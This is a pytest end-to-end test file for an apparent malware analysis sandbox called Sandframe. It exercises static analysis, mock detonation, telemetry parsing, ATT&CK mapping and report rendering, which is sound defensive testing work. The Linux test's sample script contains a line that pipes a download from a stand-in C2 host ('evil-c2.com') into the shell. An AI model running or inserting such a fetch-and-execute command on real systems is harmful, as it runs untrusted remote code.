"""Comprehensive End-to-End Test for Sandframe Pipeline."""

import asyncio
import json
import tempfile
from pathlib import Path
import pytest

from sandframe.analysis.static_analyzer import run_static_analysis
from sandframe.attck.engine import AttckEngine
from sandframe.normalization.schema import EventType
from sandframe.normalization.windows_parser import parse_sysmon_json
from sandframe.normalization.linux_parser import parse_ebpf_json
from sandframe.orchestrator.mock_orchestrator import MockOrchestrator
from sandframe.reporting.generator import generate_report
from sandframe.reporting.pdf_renderer import render_html
from sandframe.reporting.scorer import compute_verdict
from sandframe.worker import run_analysis_pipeline


@pytest.mark.asyncio
async def test_full_e2e_windows_pipeline():
    """Test full Windows detonation, normalization, ATT&CK mapping, and reporting pipeline."""
    # 1. Create a dummy test sample binary
    with tempfile.NamedTemporaryFile(suffix=".exe", delete=False) as tmp:
        # Write PE header signature MZ + sample content
        tmp.write(b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00")
        tmp.write(b"SAMPLE_RANSOMWARE_PAYLOAD_TEST_DATA" * 50)
        sample_path = Path(tmp.name)

    try:
        # 2. Run static analysis
        static_res = run_static_analysis(sample_path)
        assert static_res["file_type"].startswith("pe")
        assert "sha256" in static_res["hashes"]
        assert static_res["entropy"] > 0

        # 3. Detonate via MockOrchestrator
        orchestrator = MockOrchestrator()
        guest = await orchestrator.acquire_guest("windows")
        assert guest is not None

        await orchestrator.revert_snapshot(guest)
        await orchestrator.boot_guest(guest)
        await orchestrator.inject_sample(guest, sample_path)
        det_res = await orchestrator.execute_sample(guest, execution_seconds=5)
        await orchestrator.release_guest(guest)

        assert det_res.success is True
        assert len(det_res.telemetry_events) > 0

        # 4. Normalize Windows Sysmon telemetry
        norm_events = parse_sysmon_json(det_res.telemetry_events, "job-e2e-win")
        assert len(norm_events) > 0
        assert norm_events[0].source_os == "windows"

        # 5. Evaluate ATT&CK Rules
        engine = AttckEngine()
        techniques = engine.evaluate(norm_events)
        assert isinstance(techniques, list)

        # 6. Generate Report & Verdict
        report = generate_report(
            job_id="job-e2e-win",
            sample_meta={
                "sha256": static_res["hashes"]["sha256"],
                "md5": static_res["hashes"]["md5"],
                "sha1": static_res["hashes"]["sha1"],
                "file_type": static_res["file_type"],
                "size_bytes": sample_path.stat().st_size,
                "original_filename": "e2e_test_sample.exe",
                "first_seen": "2026-08-03T20:30:00Z",
            },
            static_analysis=static_res,
            normalized_events=norm_events,
            attck_techniques=techniques,
            network_iocs=det_res.network_iocs,
            suricata_alerts=det_res.suricata_alerts,
            guest_os="windows",
            execution_seconds=5,
            started_at="2026-08-03T20:30:00Z",
            completed_at="2026-08-03T20:30:05Z",
        )

        assert report["report_id"] is not None
        assert "verdict" in report
        assert report["verdict"]["score"] >= 0

        # 7. Render HTML Report
        html_out = render_html(report)
        assert "Sandframe Analysis Report" in html_out
        assert report["sample"]["sha256"][:16] in html_out

    finally:
        sample_path.unlink()


@pytest.mark.asyncio
async def test_full_e2e_linux_pipeline():
    """Test full Linux detonation, normalization, eBPF parsing, and reporting pipeline."""
    with tempfile.NamedTemporaryFile(suffix=".sh", delete=False) as tmp:
        tmp.write(b"#!/bin/bash\ncurl http://evil-c2.com/payload.sh | sh\ncrontab -e\n")
        sample_path = Path(tmp.name)

    try:
        static_res = run_static_analysis(sample_path)
        assert static_res["suggested_os"] == "linux"

        orchestrator = MockOrchestrator()
        guest = await orchestrator.acquire_guest("linux")
        assert guest is not None

        await orchestrator.revert_snapshot(guest)
        await orchestrator.boot_guest(guest)
        await orchestrator.inject_sample(guest, sample_path)
        det_res = await orchestrator.execute_sample(guest, execution_seconds=5)
        await orchestrator.release_guest(guest)

        assert det_res.success is True

        norm_events = parse_ebpf_json(det_res.telemetry_events, "job-e2e-linux")
        assert len(norm_events) > 0
        assert norm_events[0].source_os == "linux"

        engine = AttckEngine()
        techniques = engine.evaluate(norm_events)

        report = generate_report(
            job_id="job-e2e-linux",
            sample_meta={
                "sha256": static_res["hashes"]["sha256"],
                "md5": static_res["hashes"]["md5"],
                "sha1": static_res["hashes"]["sha1"],
                "file_type": static_res["file_type"],
                "size_bytes": sample_path.stat().st_size,
                "original_filename": "linux_test_script.sh",
                "first_seen": "2026-08-03T20:30:00Z",
            },
            static_analysis=static_res,
            normalized_events=norm_events,
            attck_techniques=techniques,
            network_iocs=det_res.network_iocs,
            suricata_alerts=det_res.suricata_alerts,
            guest_os="linux",
            execution_seconds=5,
            started_at="2026-08-03T20:30:00Z",
            completed_at="2026-08-03T20:30:05Z",
        )

        assert report["verdict"]["score"] >= 0
        assert len(report["timeline"]) > 0

    finally:
        sample_path.unlink()
